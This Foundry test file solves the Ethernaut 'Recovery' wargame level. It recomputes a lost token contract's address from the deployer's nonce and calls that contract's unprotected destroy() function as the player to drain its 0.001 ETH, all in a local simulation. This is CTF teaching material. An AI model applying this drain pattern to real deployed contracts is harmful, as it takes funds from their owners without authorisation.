// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test, console2} from "forge-std/Test.sol";
import {Recovery} from "../src/17-Recovery.sol";
import {ISimpleToken} from "../src/interfaces/ISimpleToken.sol";

contract RecoveryTest is Test {
    Recovery public recovery;

    address public factory = makeAddr("factory");
    address public player = makeAddr("player");
    uint256 public initialDeposit = 0.001 ether;

    function setUp() public {
        vm.deal(factory, 1 ether);

        vm.startPrank(factory);
        recovery = new Recovery();
        // Deploys SimpleToken at Recovery's nonce = 1 without saving or returning the address
        recovery.generateToken("InitialToken", 100000);

        // Simulate Ethernaut factory sending 0.001 ETH to the newly created SimpleToken
        address createdToken = vm.computeCreateAddress(address(recovery), 1);
        (bool ok,) = createdToken.call{value: initialDeposit}("");
        require(ok, "Setup ETH transfer failed");
        vm.stopPrank();
    }

    function test_ManualRlpCreateAddressMatchesFoundryHelper() public view {
        address manualAddress = address(
            uint160(uint256(keccak256(abi.encodePacked(bytes1(0xd6), bytes1(0x94), address(recovery), bytes1(0x01)))))
        );
        address helperAddress = vm.computeCreateAddress(address(recovery), 1);

        assertEq(manualAddress, helperAddress, "Manual RLP CREATE address mismatch");
        assertEq(manualAddress.balance, initialDeposit, "Lost token should hold 0.001 ETH");
        assertEq(ISimpleToken(manualAddress).name(), "InitialToken", "Unexpected token name");
    }

    function test_RecoverAndDrainLostTokenBalance() public {
        address lostToken = address(
            uint160(uint256(keccak256(abi.encodePacked(bytes1(0xd6), bytes1(0x94), address(recovery), bytes1(0x01)))))
        );

        uint256 playerBalanceBefore = player.balance;
        assertEq(lostToken.balance, initialDeposit);

        vm.prank(player);
        ISimpleToken(lostToken).destroy(payable(player));

        assertEq(lostToken.balance, 0, "Lost token was not drained");
        assertEq(player.balance, playerBalanceBefore + initialDeposit, "Player did not receive ETH");
        console2.log("Local PoC Success: Recovered SimpleToken at:", lostToken);
        console2.log("Lost token balance after destroy():", lostToken.balance);
    }
}
